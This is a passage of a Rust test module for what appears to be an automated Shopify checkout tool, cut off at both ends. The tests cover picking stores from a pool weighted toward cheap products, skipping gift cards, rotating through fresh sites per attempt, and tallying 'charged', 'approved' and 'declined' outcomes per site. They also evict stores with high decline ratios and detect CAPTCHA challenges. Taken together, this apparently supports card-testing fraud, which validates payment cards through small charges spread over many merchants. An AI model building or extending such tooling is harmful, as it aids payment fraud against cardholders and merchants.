            {"Site":" Shop.Example.COM/ ","VariantId":12345,"Lowest_Variant_Price":"$19.99 USD"},
            {"Site":"https://Shop.Example.COM","VariantId":"999","Lowest_Variant_Price":"EUR 9,99"},
            {"Site":"other.example/","VariantId":"77","Lowest_Variant_Price":"1,299.00 USD"},
            {"Site":"unknown-price.example","VariantId":55,"Lowest_Variant_Price":"not a price"},
            {"Site":"no-variant.example"},
            {"VariantId":"88","Lowest_Variant_Price":"3.00"},
            {"Site":"blank-variant.example","VariantId":"   ","Lowest_Variant_Price":"3.00"},
            {"Site":"","VariantId":"1","Lowest_Variant_Price":"1.00"},
            "not-an-object"
        ]"#;
        std::fs::write(&path, body).expect("write sites json");
        let pool = load_site_info_json(&path).expect("parse sites json");
        assert_eq!(pool.len(), 3);
        let deduped = pool
            .get("https://Shop.Example.COM")
            .expect("normalized deduped entry");
        assert_eq!(deduped.url, "https://Shop.Example.COM");
        assert_eq!(deduped.variant_id, "999");
        assert_eq!(deduped.price, 9.99);
        assert!(deduped.price_known);

        let other = pool.get("https://other.example").expect("other entry");
        assert_eq!(other.variant_id, "77");
        assert_eq!(other.price, 1299.0);
        assert!(other.price_known);

        let unknown = pool
            .get("https://unknown-price.example")
            .expect("unknown price entry");
        assert_eq!(unknown.variant_id, "55");
        assert_eq!(unknown.price, SITE_PRICE_UNKNOWN);
        assert!(unknown.price_known);

        let malformed = site_temp_path("sites_json_malformed", ".json");
        std::fs::write(&malformed, "{not json").expect("write malformed");
        assert!(load_site_info_json(&malformed).is_none());
        assert!(load_site_info_json(site_temp_path("sites_json_missing", ".json")).is_none());
        let _ = std::fs::remove_file(&path);
        let _ = std::fs::remove_file(&malformed);
    }

    #[test]
    fn site_url_and_price_helpers_match_go_parity() {
        assert_eq!(site_normalize_url(" Example.COM/ "), "https://Example.COM");
        assert_eq!(
            site_normalize_url("http://example.com///"),
            "http://example.com"
        );
        assert_eq!(
            site_normalize_url("https://example.com/path/?q=1"),
            "https://example.com/path/?q=1"
        );
        assert_eq!(
            site_normalize_url("https://example.com/path/"),
            "https://example.com/path"
        );
        assert_eq!(site_normalize_url("   "), "");

        assert!(site_url_matches("Example.COM/", "https://Example.COM"));
        assert!(!site_url_matches(
            "https://Example.COM",
            "https://example.com"
        ));
        assert!(!site_url_matches("", ""));
        assert!(!site_url_matches("one.example", "two.example"));

        assert_eq!(parse_price_float("$19.99 USD"), 19.99);
        assert_eq!(parse_price_float("9,99 USD"), 9.99);
        assert_eq!(parse_price_float("1,299.00 USD"), 1299.0);
        assert_eq!(parse_price_float("EUR 9.99"), 9.99);
        assert_eq!(parse_price_float("1,299"), 1299.0);
        assert_eq!(parse_price_float("$0.00"), 0.0);
        assert_eq!(parse_price_float("no price here"), SITE_PRICE_UNKNOWN);
        assert_eq!(parse_price_float(""), SITE_PRICE_UNKNOWN);
        assert_eq!(site_parse_price_token("9,99"), Some(9.99));
        assert_eq!(site_parse_price_token("."), None);
        assert_eq!(site_parse_price_token("abc"), None);
    }

    #[test]
    fn deny_list_filtering_matching_and_append_to_temp_file() {
        let deny_path = site_temp_path("deny", ".txt");
        std::fs::write(
            &deny_path,
            "# comment\n\nDenied.Example.com/\nhttps://Other.Example/\n",
        )
        .expect("write deny list");
        let denied = read_deny_list_file(&deny_path);
        assert_eq!(denied.len(), 2);
        assert!(deny_list_matches("https://denied.example.com", &denied));
        assert!(deny_list_matches("https://DENIED.EXAMPLE.COM/", &denied));
        assert!(deny_list_matches("https://other.example", &denied));
        assert!(!deny_list_matches("https://allowed.example", &denied));
        assert!(!deny_list_matches("", &denied));

        let txt_path = site_temp_path("filter_sites", ".txt");
        std::fs::write(
            &txt_path,
            "denied.example.com\nallowed.example\nOther.Example/\n",
        )
        .expect("write site txt");
        let missing_json = site_temp_path("filter_missing", ".json");
        let filtered = load_site_pool_from_paths(&missing_json, &txt_path, &deny_path);
        assert_eq!(filtered.len(), 1);
        assert!(filtered.contains_key("https://allowed.example"));

        let json_path = site_temp_path("filter_sites", ".json");
        std::fs::write(
            &json_path,
            r#"[{"Site":"json.example","VariantId":"1","Lowest_Variant_Price":"4.00"}]"#,
        )
        .expect("write site json");
        let preferred = load_site_pool_from_paths(&json_path, &txt_path, &deny_path);
        assert_eq!(preferred.len(), 1);
        assert!(preferred.contains_key("https://json.example"));

        assert!(deny_list_site_to_path("Fresh.Example.com/", &deny_path));
        assert!(!deny_list_site_to_path(
            "https://Fresh.Example.com",
            &deny_path
        ));
        assert!(!deny_list_site_to_path("   ", &deny_path));
        let content = std::fs::read_to_string(&deny_path).expect("read deny list");
        assert!(content.ends_with("https://Fresh.Example.com\n"));
        assert!(read_deny_list_file(&deny_path)
            .iter()
            .any(|entry| entry == "https://Fresh.Example.com"));

        let _ = std::fs::remove_file(&deny_path);
        let _ = std::fs::remove_file(&txt_path);
        let _ = std::fs::remove_file(&json_path);
    }

    #[test]
    fn pick_site_tier_weights_unknown_mid_and_fallback_deterministic() {
        let mut pool = HashMap::new();
        pool.insert(
            "https://budget.example".to_string(),
            site_test_info("https://budget.example", 4.0, true),
        );
        pool.insert(
            "https://mid.example".to_string(),
            site_test_info("https://mid.example", 10.0, true),
        );
        pool.insert(
            "https://high.example".to_string(),
            site_test_info("https://high.example", 20.0, true),
        );
        let pick = |roll: f64| pick_site_from_pool_with_roll(&pool, None, None, roll, |_| 0);
        assert_eq!(pick(0.0).as_deref(), Some("https://budget.example"));
        assert_eq!(pick(0.59).as_deref(), Some("https://budget.example"));
        assert_eq!(pick(0.60).as_deref(), Some("https://mid.example"));
        assert_eq!(pick(0.899).as_deref(), Some("https://mid.example"));
        assert_eq!(pick(0.90).as_deref(), Some("https://high.example"));
        assert_eq!(pick(0.999).as_deref(), Some("https://high.example"));

        assert_eq!(SITE_TIER_BUDGET_MAX, 5.0);
        assert_eq!(SITE_TIER_MID_MAX, 15.0);
        assert_eq!(SITE_TIER_BUDGET_WEIGHT, 0.60);
        assert_eq!(SITE_TIER_MID_WEIGHT, 0.30);
        assert_eq!(SITE_TIER_HIGH_WEIGHT, 0.10);
        assert_eq!(SITE_TIER_BUDGET_CUT, 0.60);
        assert_eq!(SITE_TIER_MID_CUT, 0.90);
        assert_eq!(
            site_price_tier(&site_test_info("a", 5.0, true)),
            SitePriceTier::Budget
        );
        assert_eq!(
            site_price_tier(&site_test_info("a", 5.0001, true)),
            SitePriceTier::Mid
        );
        assert_eq!(
            site_price_tier(&site_test_info("a", 15.0, true)),
            SitePriceTier::Mid
        );
        assert_eq!(
            site_price_tier(&site_test_info("a", 15.01, true)),
            SitePriceTier::High
        );
        assert_eq!(
            site_price_tier(&site_test_info("a", SITE_PRICE_UNKNOWN, false)),
            SitePriceTier::Mid
        );

        let mut unknown_mid = HashMap::new();
        unknown_mid.insert(
            "https://unknown.example".to_string(),
            site_test_info("https://unknown.example", SITE_PRICE_UNKNOWN, false),
        );
        unknown_mid.insert(
            "https://budget.example".to_string(),
            site_test_info("https://budget.example", 4.0, true),
        );
        assert_eq!(
            pick_site_from_pool_with_roll(&unknown_mid, None, None, 0.70, |_| 0).as_deref(),
            Some("https://unknown.example")
        );
        // High tier empty, roll >= mid cut -> fallback to first non-empty tier (budget).
        assert_eq!(
            pick_site_from_pool_with_roll(&unknown_mid, None, None, 0.95, |_| 0).as_deref(),
            Some("https://budget.example")
        );

        let mut two_budget = HashMap::new();
        two_budget.insert(
            "https://a.example".to_string(),
            site_test_info("https://a.example", 3.0, true),
        );
        two_budget.insert(
            "https://b.example".to_string(),
            site_test_info("https://b.example", 3.0, true),
        );
        let first =
            pick_site_from_pool_with_roll(&two_budget, None, None, 0.1, |_| 0).expect("first pick");
        let second = pick_site_from_pool_with_roll(&two_budget, None, None, 0.1, |_| 1)
            .expect("second pick");
        assert_ne!(first, second);
        assert!(two_budget.contains_key(&first));
        assert!(two_budget.contains_key(&second));
    }

    #[test]
    fn pick_site_filters_prices_tried_health_and_empty_deterministic() {
        let mut min_pool = HashMap::new();
        min_pool.insert(
            "https://min.example".to_string(),
            site_test_info("https://min.example", 0.01, true),
        );
        min_pool.insert(
            "https://zero.example".to_string(),
            site_test_info("https://zero.example", 0.0, true),
        );
        assert_eq!(
            pick_site_from_pool_with_roll(&min_pool, None, None, 0.1, |_| 0),
            None
        );
        min_pool.insert(
            "https://usable.example".to_string(),
            site_test_info("https://usable.example", 0.02, true),
        );
        let mut pick_called = false;
        assert_eq!(
            pick_site_from_pool_with_roll(&min_pool, None, None, 0.1, |_| {
                pick_called = true;
                0
            })
            .as_deref(),
            Some("https://usable.example")
        );
        assert!(
            !pick_called,
            "single survivor short-circuits without roll/pick"
        );

        let mut max_pool = HashMap::new();
        max_pool.insert(
            "https://expensive.example".to_string(),
            site_test_info("https://expensive.example", 20.0, true),
        );
        max_pool.insert(
            "https://unknown.example".to_string(),
            site_test_info("https://unknown.example", SITE_PRICE_UNKNOWN, false),
        );
        assert_eq!(
            pick_site_from_pool_with_roll(&max_pool, None, Some(15.0), 0.1, |_| 0),
            None
        );
        assert_eq!(
            pick_site_from_pool_with_roll(&max_pool, None, Some(SITE_PRICE_UNKNOWN), 0.1, |_| 0)
                .as_deref(),
            Some("https://expensive.example")
        );
        assert_eq!(
            pick_site_from_pool_with_roll(&max_pool, None, None, 0.95, |_| 0).as_deref(),
            Some("https://expensive.example")
        );
        max_pool.insert(
            "https://allowed.example".to_string(),
            site_test_info("https://allowed.example", 15.0, true),
        );
        assert_eq!(
            pick_site_from_pool_with_roll(&max_pool, None, Some(15.0), 0.1, |_| 0).as_deref(),
            Some("https://allowed.example")
        );

        let mut unknown_only = HashMap::new();
        unknown_only.insert(
            "https://unknown.example".to_string(),
            site_test_info("https://unknown.example", SITE_PRICE_UNKNOWN, false),
        );
        assert_eq!(
            pick_site_from_pool_with_roll(&unknown_only, None, None, 0.1, |_| 0).as_deref(),
            Some("https://unknown.example")
        );
        assert_eq!(
            pick_site_from_pool_with_roll(
                &unknown_only,
                None,
                Some(SITE_PRICE_UNKNOWN),
                0.1,
                |_| 0
            ),
            None
        );

        let mut tried_pool = HashMap::new();
        tried_pool.insert(
            "https://tried-a.example".to_string(),
            site_test_info("https://tried-a.example", 4.0, true),
        );
        tried_pool.insert(
            "https://tried-b.example".to_string(),
            site_test_info("https://tried-b.example", 4.0, true),
        );
        let mut tried = HashSet::new();
        tried.insert("https://tried-a.example".to_string());
        assert_eq!(
            pick_site_from_pool_with_roll(&tried_pool, Some(&tried), None, 0.1, |_| 0).as_deref(),
            Some("https://tried-b.example")
        );
        tried.insert("https://tried-b.example".to_string());
        assert_eq!(
            pick_site_from_pool_with_roll(&tried_pool, Some(&tried), None, 0.1, |_| 0),
            None
        );
        assert_eq!(
            pick_site_from_pool_with_roll(&HashMap::new(), None, None, 0.1, |_| 0),
            None
        );

        let unhealthy_url = format!("https://pick-unhealthy-{}.example", std::process::id());
        for _ in 0..8 {
            assert!(record_site_result(&unhealthy_url, "declined"));
        }
        let mut health_pool = HashMap::new();
        health_pool.insert(
            unhealthy_url.clone(),
            site_test_info(&unhealthy_url, 4.0, true),
        );
        assert_eq!(
            pick_site_from_pool_with_roll(&health_pool, None, None, 0.1, |_| 0),
            None
        );
        health_pool.insert(
            "https://pick-healthy.example".to_string(),
            site_test_info("https://pick-healthy.example", 4.0, true),
        );
        assert_eq!(
            pick_site_from_pool_with_roll(&health_pool, None, None, 0.1, |_| 0).as_deref(),
            Some("https://pick-healthy.example")
        );
    }

    #[test]
    fn site_health_stats_record_outcomes_threshold_ratio_and_ttl() {
        assert_eq!(SITE_STATS_MIN_SAMPLES, 8);
        assert_eq!(SITE_STATS_DECLINE_CAP, 0.78);
        assert_eq!(SITE_STATS_TTL_SECONDS, 86400);
        assert_eq!(SITE_MAX_ATTEMPTS, 3);
        assert_eq!(SITE_MAX_RETRIES, 2);

        let prefix = format!("health-{}-{}", std::process::id(), std::process::id());
        let counters_url = format!("https://{prefix}-counters.example");
        assert!(!record_site_result("", "charged"));
        assert!(record_site_result(&counters_url, "charged"));
        assert!(record_site_result(&counters_url, "approved"));
        assert!(record_site_result(&counters_url, "declined"));
        assert!(record_site_result(&counters_url, "error"));
        assert!(record_site_result(&counters_url, "unexpected"));
        let snapshot = site_stats_snapshot();
        let stat = snapshot.get(&counters_url).expect("stats recorded");
        assert_eq!(stat.charged, 1);
        assert_eq!(stat.approved, 1);
        assert_eq!(stat.declined, 1);
        assert_eq!(stat.errors, 2);
        assert!(stat.last_ts > 0);
        assert!(site_stats_total() >= 1);
        assert!(format!("{stat} {stat:?}").contains("SiteStat"));
        assert!(format!(
            "{} {:?}",
            site_test_info("https://x.example", 4.0, true),
            site_test_info("https://x.example", 4.0, true)
        )
        .contains("SiteInfo"));

        let under_min = format!("https://{prefix}-under-min.example");
        for _ in 0..7 {
            assert!(record_site_result_at(&under_min, "declined", 1000));
        }
        assert!(site_healthy(&under_min, 1000));
        assert!(record_site_result_at(&under_min, "declined", 1000));
        assert!(!site_healthy(&under_min, 1000));

        let ratio_url = format!("https://{prefix}-ratio.example");
        for _ in 0..39 {
            assert!(record_site_result_at(&ratio_url, "declined", 2000));
        }
        for _ in 0..11 {
            assert!(record_site_result_at(&ratio_url, "charged", 2000));
        }
        assert!(site_healthy(&ratio_url, 2000));
        assert!(record_site_result_at(&ratio_url, "error", 2000));
        assert!(!site_healthy(&ratio_url, 2000));

        let ttl_url = format!("https://{prefix}-ttl.example");
        for _ in 0..8 {
            assert!(record_site_result_at(&ttl_url, "declined", 3000));
        }
        assert!(!site_healthy(&ttl_url, 3000));
        assert!(!site_healthy(&ttl_url, 3000 + SITE_STATS_TTL_SECONDS));
        assert!(site_healthy(&ttl_url, 3000 + SITE_STATS_TTL_SECONDS + 1));
        assert!(!site_stats_snapshot().contains_key(&ttl_url));
        assert!(site_healthy("", 0));
        assert!(site_healthy("https://never-seen-health.example", 0));
    }

    #[test]
    fn eviction_removes_from_pool_persists_deny_list_and_rewrites_files() {
        assert!(is_site_code_evictable("MERCHANDISE_OUT_OF_STOCK"));
        assert!(is_site_code_evictable("product_not_found"));
        assert!(is_site_code_evictable("VALIDATION_CUSTOM"));
        assert!(!is_site_code_evictable("CAPTCHA_REQUIRED"));
        assert!(!is_site_code_evictable(""));

        let pid = std::process::id();
        let site_a = format!("https://evict-a-{pid}.example");
        let site_b = format!("https://evict-b-{pid}.example");
        let mut pool = HashMap::new();
        pool.insert(site_a.clone(), site_test_info(&site_a, 4.0, true));
        pool.insert(site_b.clone(), site_test_info(&site_b, 4.0, true));
        store_site_pool(&pool);
        assert!(pool_has_site(&site_a));
        let bare_a = site_a.trim_start_matches("https://");
        assert!(pool_has_site(&format!("{bare_a}/")));
        assert!(!pool_has_site(""));
        assert!(!pool_has_site("https://not-in-pool.example"));

        let deny_path = site_temp_path("evict_deny", ".txt");
        assert!(evict_and_deny_site_to_path(&site_a, None, &deny_path));
        assert!(!pool_has_site(&site_a));
        assert!(pool_has_site(&site_b));
        assert_eq!(
            std::fs::read_to_string(&deny_path).expect("read deny"),
            format!("{site_a}\n")
        );
        assert!(!evict_and_deny_site_to_path(&site_a, None, &deny_path));
        assert_eq!(
            std::fs::read_to_string(&deny_path).expect("read deny"),
            format!("{site_a}\n")
        );

        let txt_path = site_temp_path("evict_sites", ".txt");
        std::fs::write(
            &txt_path,
            "# keep comment\nhttps://keep.example\nevict-txt.example/\nlast.example\n",
        )
        .expect("write txt");
        evict_rewrite_txt_file(&txt_path, "https://evict-txt.example");
        assert_eq!(
            std::fs::read_to_string(&txt_path).expect("read rewritten txt"),
            "# keep comment\nhttps://keep.example\nlast.example\n"
        );

        let json_path = site_temp_path("evict_sites", ".json");
        std::fs::write(
            &json_path,
            r#"[
                {"Site":"https://remove-json.example","VariantId":"1","Lowest_Variant_Price":"4.00"},
                {"Site":"https://keep-json.example","VariantId":"2","Lowest_Variant_Price":"9.00"}
            ]"#,
        )
        .expect("write json");
        evict_rewrite_json_file(&json_path, "remove-json.example/");
        let kept: Vec<Value> =
            serde_json::from_str(&std::fs::read_to_string(&json_path).expect("read json"))
                .expect("parse rewritten json");
        assert_eq!(kept.len(), 1);
        assert_eq!(kept[0]["Site"], "https://keep-json.example");
        assert!(std::fs::read_to_string(&json_path)
            .expect("read json text")
            .ends_with('\n'));

        let site_c = format!("https://evict-c-{pid}.example");
        let site_d = format!("https://evict-d-{pid}.example");
        let mut pool2 = HashMap::new();
        pool2.insert(site_c.clone(), site_test_info(&site_c, 4.0, true));
        pool2.insert(site_d.clone(), site_test_info(&site_d, 4.0, true));
        store_site_pool(&pool2);
        assert!(evict_site_on_evictable_code_to_path(
            &site_c,
            "MERCHANDISE_OUT_OF_STOCK",
            false,
            None,
            &deny_path
        ));
        assert!(!pool_has_site(&site_c));
        assert!(pool_has_site(&site_d));
        assert!(!evict_site_on_evictable_code_to_path(
            &site_d,
            "MERCHANDISE_OUT_OF_STOCK",
            true,
            None,
            &deny_path
        ));
        assert!(pool_has_site(&site_d));
        assert!(!evict_site_on_evictable_code_to_path(
            &site_d,
            "CAPTCHA_REQUIRED",
            false,
            None,
            &deny_path
        ));
        assert!(pool_has_site(&site_d));

        let _ = std::fs::remove_file(&deny_path);
        let _ = std::fs::remove_file(&txt_path);
        let _ = std::fs::remove_file(&json_path);
    }

    #[test]
    fn select_attempt_site_pins_bypasses_random_and_uses_tried_fresh_picks() {
        let mut pool = HashMap::new();
        for name in ["attempt-a", "attempt-b", "attempt-c"] {
            let url = format!("https://{name}.example");
            pool.insert(url.clone(), site_test_info(&url, 4.0, true));
        }
        let mut tried = HashSet::new();
        assert_eq!(
            select_attempt_site(&pool, Some(" Pinned.Example.com/ "), &mut tried, Some(1.0))
                .as_deref(),
            Some("https://Pinned.Example.com")
        );
        assert!(tried.contains("https://Pinned.Example.com"));
        assert_eq!(
            select_attempt_site(&pool, Some("Pinned.Example.com"), &mut tried, Some(1.0))
                .as_deref(),
            Some("https://Pinned.Example.com")
        );

        let mut tried = HashSet::new();
        let mut picked = Vec::new();
        for _ in 0..SITE_MAX_ATTEMPTS {
            let site =
                select_attempt_site(&pool, None, &mut tried, None).expect("fresh site for attempt");
            assert!(pool.contains_key(&site));
            picked.push(site);
        }
        assert_eq!(tried.len(), SITE_MAX_ATTEMPTS);
        assert_ne!(picked[0], picked[1]);
        assert_ne!(picked[0], picked[2]);
        assert_ne!(picked[1], picked[2]);
        assert_eq!(select_attempt_site(&pool, None, &mut tried, None), None);

        let mut max_tried = HashSet::new();
        assert_eq!(
            select_attempt_site(&pool, None, &mut max_tried, Some(1.0)),
            None
        );
        assert!(max_tried.is_empty());
    }

    #[test]
    fn payment_session_scope_resolves_vault_domain_then_scope_then_site_host() {
        let ctx = FlowContext::default();
        assert_eq!(ctx.payment_session_scope_or_host(), "minky.com");
        assert_eq!(payment_session_scope_or_host(&ctx), "minky.com");
        assert_ne!(ctx.payment_session_scope_or_host(), "<REDACTED_TOKEN>");

        let mut scoped = ctx.clone();
        scoped.payment_session_scope = "captured-scope.example.com".to_string();
        assert_eq!(
            scoped.payment_session_scope_or_host(),
            "captured-scope.example.com"
        );

        assert_eq!(
            resolve_payment_session_scope(
                "<REDACTED_TOKEN>",
                Some("https://vault.example.com/path"),
                "https://shop.example.com"
            ),
            "vault.example.com"
        );
        assert_eq!(
            resolve_payment_session_scope(
                "captured-scope.example.com",
                Some("<REDACTED_TOKEN>"),
                "https://shop.example.com"
            ),
            "captured-scope.example.com"
        );
        assert_eq!(
            resolve_payment_session_scope(
                "<REDACTED_TOKEN>",
                None,
                "https://shop.example.com/cart"
            ),
            "shop.example.com"
        );

        let card = CardInput::default();
        assert_eq!(
            pci_sessions_body(&ctx, &card)["payment_session_scope"],
            json!("<REDACTED_TOKEN>")
        );
        let (_, _, body) = pci_sessions_request_parts(&ctx, &card).expect("request parts");
        let wire: Value = serde_json::from_slice(&body).expect("json body");
        assert_eq!(wire["payment_session_scope"], json!("minky.com"));
        assert_ne!(wire["payment_session_scope"], json!("<REDACTED_TOKEN>"));

        let mut session = DynamicSession::new(FlowContext::default()).expect("client");
        assert_eq!(session.resolved_payment_session_scope(), "minky.com");
        session.capture_checkout_html(
            r#"{"hostedFieldsUrl":"https://checkout.pci.shopifyinc.com/build/abc1234/hosted_fields.html","vaultDomain":"vault.example.com"}"#,
        );
        assert_eq!(
            session.resolved_payment_session_scope(),
            "vault.example.com"
        );
        let (_, _, body) = pci_sessions_request_parts_with_scope(
            session.ctx(),
            &card,
            &session.resolved_payment_session_scope(),
        )
        .expect("dynamic request parts");
        let wire: Value = serde_json::from_slice(&body).expect("json body");
        assert_eq!(wire["payment_session_scope"], json!("vault.example.com"));
    }

    #[test]
    fn pci_sessions_capture_records_missing_id_without_placeholder() {
        let mut session = DynamicSession::new(FlowContext::default()).expect("client");
        assert!(!session.capture_pci_sessions_json(&json!({
            "error": {
                "code": "TOKENIZATION_FAILED",
                "message": "localized PII that must not be logged"
            }
        })));
        assert_eq!(
            session.captured_fields().pci_sessions_error.as_deref(),
            Some("TOKENIZATION_FAILED")
        );
        assert!(!session.captured_fields().vault_session_id_captured);
        assert!(!format!("{:?}", session.captured_fields()).contains("localized PII"));

        assert!(!session.capture_pci_sessions_json(&json!({"ok": true})));
        assert_eq!(
            session.captured_fields().pci_sessions_error.as_deref(),
            Some("missing_id")
        );

        assert!(session.capture_pci_sessions_json(&json!({"id": "real-vault-id"})));
        assert!(session.captured_fields().pci_sessions_error.is_none());
        assert!(session.captured_fields().vault_session_id_captured);
        assert_eq!(session.ctx().vault_session_id, "real-vault-id");

        assert!(!session.capture_pci_sessions_json(&json!({"id": "<REDACTED_TOKEN>"})));
        assert_eq!(session.ctx().vault_session_id, "real-vault-id");
        assert_eq!(
            session.captured_fields().pci_sessions_error.as_deref(),
            Some("missing_id")
        );
    }

    #[test]
    fn product_selection_skips_sold_out_gift_card_zero_price_and_picks_first_valid() {
        let sample = json!({
            "products": [
                {
                    "id": 1,
                    "handle": "sold-out",
                    "product_type": "Shirt",
                    "variants": [
                        {"id": 10, "available": false, "price": "5.00", "requires_shipping": true}
                    ]
                },
                {
                    "id": 2,
                    "handle": "gift-card",
                    "product_type": "Gift Card",
                    "variants": [
                        {"id": 20, "available": true, "price": "25.00"}
                    ]
                },
                {
                    "id": 3,
                    "handle": "zero-price",
                    "product_type": "Mug",
                    "variants": [
                        {"id": 30, "available": true, "price": "0.00"}
                    ]
                },
                {
                    "id": 4,
                    "handle": "missing-variant-id",
                    "product_type": "Mug",
                    "variants": [
                        {"available": true, "price": "3.00"}
                    ]
                },
                {
                    "id": 5,
                    "handle": "good-product",
                    "product_type": "Misc",
                    "currency": "GBP",
                    "variants": [
                        {"id": 50, "available": false, "price": "9.99"},
                        {"id": 51, "available": true, "price": "12.50", "requires_shipping": false}
                    ]
                }
            ]
        });
        let selected =
            ProductSelection::from_products_json(&sample.to_string()).expect("product selection");
        assert_eq!(selected.product_id, "5");
        assert_eq!(selected.variant_id, "51");
        assert_eq!(selected.handle, "good-product");
        assert!(!selected.requires_shipping);
        assert_eq!(selected.price, 12.5);
        assert_eq!(selected.currency.as_deref(), Some("GBP"));

        let alias = select_product_from_json(&sample.to_string()).expect("alias selection");
        assert_eq!(alias, selected);

        let gift_variant = json!({
            "products": [{
                "id": "p1",
                "handle": "x",
                "product_type": "Misc",
                "variants": [
                    {"id": "v1", "available": true, "price": 5.0, "gift_card": true}
                ]
            }]
        });
        assert!(select_product(&gift_variant).is_err());
        assert!(select_product_from_products_json("{\"products\":[]}").is_err());
        assert!(select_product_from_products_json("not json").is_err());
    }

    #[test]
    fn poll_plan_clamps_delay_and_maps_terminal_receipt_states() {
        assert_eq!(clamp_poll_delay_ms(0), 0);
        assert_eq!(clamp_poll_delay_ms(250), 250);
        assert_eq!(clamp_poll_delay_ms(60_000), MAX_POLL_DELAY_MS);
        assert_eq!(poll_delay_ms(None), DEFAULT_POLL_DELAY_MS);
        assert_eq!(poll_delay_ms(Some(60_000)), MAX_POLL_DELAY_MS);

        assert_eq!(
            poll_decision(Some("ProcessingReceipt"), None, false, 0, MAX_POLL_ATTEMPTS),
            PollDecision::Continue
        );
        assert!(poll_should_continue(
            Some("ProcessingReceipt"),
            None,
            false,
            0,
            MAX_POLL_ATTEMPTS
        ));
        assert!(!poll_should_continue(
            Some("ProcessingReceipt"),
            None,
            false,
            MAX_POLL_ATTEMPTS,
            MAX_POLL_ATTEMPTS
        ));
        assert_eq!(
            poll_decision(Some("ProcessedReceipt"), None, false, 1, MAX_POLL_ATTEMPTS),
            PollDecision::Completed
        );
        assert_eq!(
            poll_decision(
                Some("FailedReceipt"),
                Some("CAPTCHA_REQUIRED"),
                true,
                1,
                MAX_POLL_ATTEMPTS
            ),
            PollDecision::CaptchaRequired
        );
        assert_eq!(
            poll_decision(
                Some("FailedReceipt"),
                Some("PAYMENT_DECLINED"),
                false,
                1,
                MAX_POLL_ATTEMPTS
            ),
            PollDecision::Failed
        );
        assert_eq!(
            poll_decision(Some("ProcessingReceipt"), None, false, 0, 0),
            PollDecision::MaxAttempts
        );
        assert!(!PollDecision::Continue.is_terminal());
        assert!(PollDecision::CaptchaRequired.is_terminal());

        let mut captured = CapturedFields::default();
        captured.poll_receipt_type = Some("ProcessingReceipt".to_string());
        captured.receipt_poll_delay_ms = Some(60_000);
        let plan = plan_poll(&captured, 0, 99);
        assert_eq!(plan.max_attempts, MAX_POLL_ATTEMPTS);
        assert_eq!(plan.decision, PollDecision::Continue);
        assert_eq!(plan.delay_ms, MAX_POLL_DELAY_MS);
        assert_eq!(plan.next_attempt, 1);

        captured.processing_error_code = Some("CAPTCHA_REQUIRED".to_string());
        captured.captcha_required = true;
        let stop = plan_poll(&captured, 1, MAX_POLL_ATTEMPTS);
        assert_eq!(stop.decision, PollDecision::CaptchaRequired);
        assert_eq!(stop.delay_ms, 0);
    }

    #[test]
    fn submit_diagnostic_extracts_typename_and_safe_error_code_only() {
        let response = json!({
            "data": {
                "submitForCompletion": {
                    "__typename": "SubmitRejected"
                }
            },
            "errors": [{
                "message": "Localized PII buyer@example.com card declined",
                "extensions": {
                    "code": "CHECKOUT_SUBMIT_REJECTED",
                    "localizedMessage": "Do not log this message"
                }
            }, {
                "extensions": {"code": "SECOND_ERROR"}
            }]
        });
        let diagnostic = SubmitDiagnostic::from_response(&response);
        assert_eq!(
            diagnostic.submit_typename.as_deref(),
            Some("SubmitRejected")
        );
        assert_eq!(
            diagnostic.first_error_code.as_deref(),
            Some("CHECKOUT_SUBMIT_REJECTED")
        );
        let rendered = format!("{diagnostic:?}");
        for forbidden in ["buyer@example.com", "Localized PII", "Do not log"] {
            assert!(!rendered.contains(forbidden));
        }

        let direct = extract_submit_diagnostic(&json!({
            "data": {"submitForCompletion": {"__typename": "SubmitSuccess"}},
            "errors": [{"code": "SIMPLE_CODE", "message": "localized only"}]
        }));
        assert_eq!(direct.submit_typename.as_deref(), Some("SubmitSuccess"));
        assert_eq!(direct.first_error_code.as_deref(), Some("SIMPLE_CODE"));

        let unsafe_code = extract_submit_diagnostic(&json!({
            "errors": [{"code": "localized message with spaces"}]
        }));
        assert!(unsafe_code.first_error_code.is_none());

        let processing = extract_submit_diagnostic(&json!({
            "data": {
                "submitForCompletion": {
                    "__typename": "SubmitRejected",
                    "processingError": {
                        "code": "CAPTCHA_REQUIRED",
                        "message": "localized PII text"
                    }
                }
            }
        }));
        assert_eq!(
            processing.first_error_code.as_deref(),
            Some("CAPTCHA_REQUIRED")
        );

        let mut session = DynamicSession::new_default().expect("client");
        session.capture_submit_json(&response);
        assert_eq!(
            session.submit_diagnostic(),
            SubmitDiagnostic {
                submit_typename: Some("SubmitRejected".to_string()),
                first_error_code: Some("CHECKOUT_SUBMIT_REJECTED".to_string()),
            }
        );
        assert_eq!(
            session.captured_fields().submit_first_error_code.as_deref(),
            Some("CHECKOUT_SUBMIT_REJECTED")
        );
    }

    #[test]
    fn proposal_capture_uses_seller_selected_delivery_strategy_direct_handle() {
        let mut session = DynamicSession::new_default().expect("client");
        let response = json!({
            "data": {
                "session": {
                    "negotiate": {
                        "result": {
                            "sellerProposal": {
                                "delivery": {
                                    "deliveryLines": [{
                                        "selectedDeliveryStrategy": {
                                            "__typename": "CompleteDeliveryStrategy",
                                            "handle": "direct-seller-handle"
                                        },
                                        "availableDeliveryStrategies": [{
                                            "handle": "direct-seller-handle",
                                            "amount": {"value": {"amount": "10.53", "currencyCode": "USD"}}
                                        }]
                                    }]
                                },
                                "deliveryExpectations": {
                                    "deliveryExpectationLines": [{"signedHandle": "signed-handle-x"}]
                                }
                            }
                        }
                    }
                }
            }
        });
        session.capture_proposal_json(&response);
        assert_eq!(session.ctx().delivery_handle, "direct-seller-handle");
        assert_eq!(session.ctx().signed_handle, "signed-handle-x");
    }

    #[test]
    fn generic_amount_fields_drive_payload_builders() {
        let mut ctx = FlowContext::default();
        ctx.currency = "USD".to_string();
        ctx.merchandise_amount = "14.00".to_string();
        ctx.shipping_amount = "10.53".to_string();
        ctx.tax_amount = "0.0".to_string();
        ctx.tax_initial_amount = "0.0".to_string();
        ctx.total_amount = "24.53".to_string();
        let shipping = proposal_variables(&ctx, ProposalStage::ShippingMethod);
        assert_eq!(
            shipping["merchandise"]["merchandiseLines"][0]["expectedTotalPrice"]["value"]["amount"],
            "14.00"
        );
        assert_eq!(
            shipping["delivery"]["deliveryLines"][0]["expectedTotalPrice"]["value"]["amount"],
            "10.53"
        );
        let submit = submit_request_body(&ctx);
        assert_eq!(
            submit["variables"]["input"]["payment"]["paymentLines"][0]["amount"]["value"]["amount"],
            "24.53"
        );
        assert_eq!(
            submit["variables"]["input"]["delivery"]["deliveryLines"][0]["expectedTotalPrice"]
                ["value"]["amount"],
            "10.53"
        );
    }

    #[test]
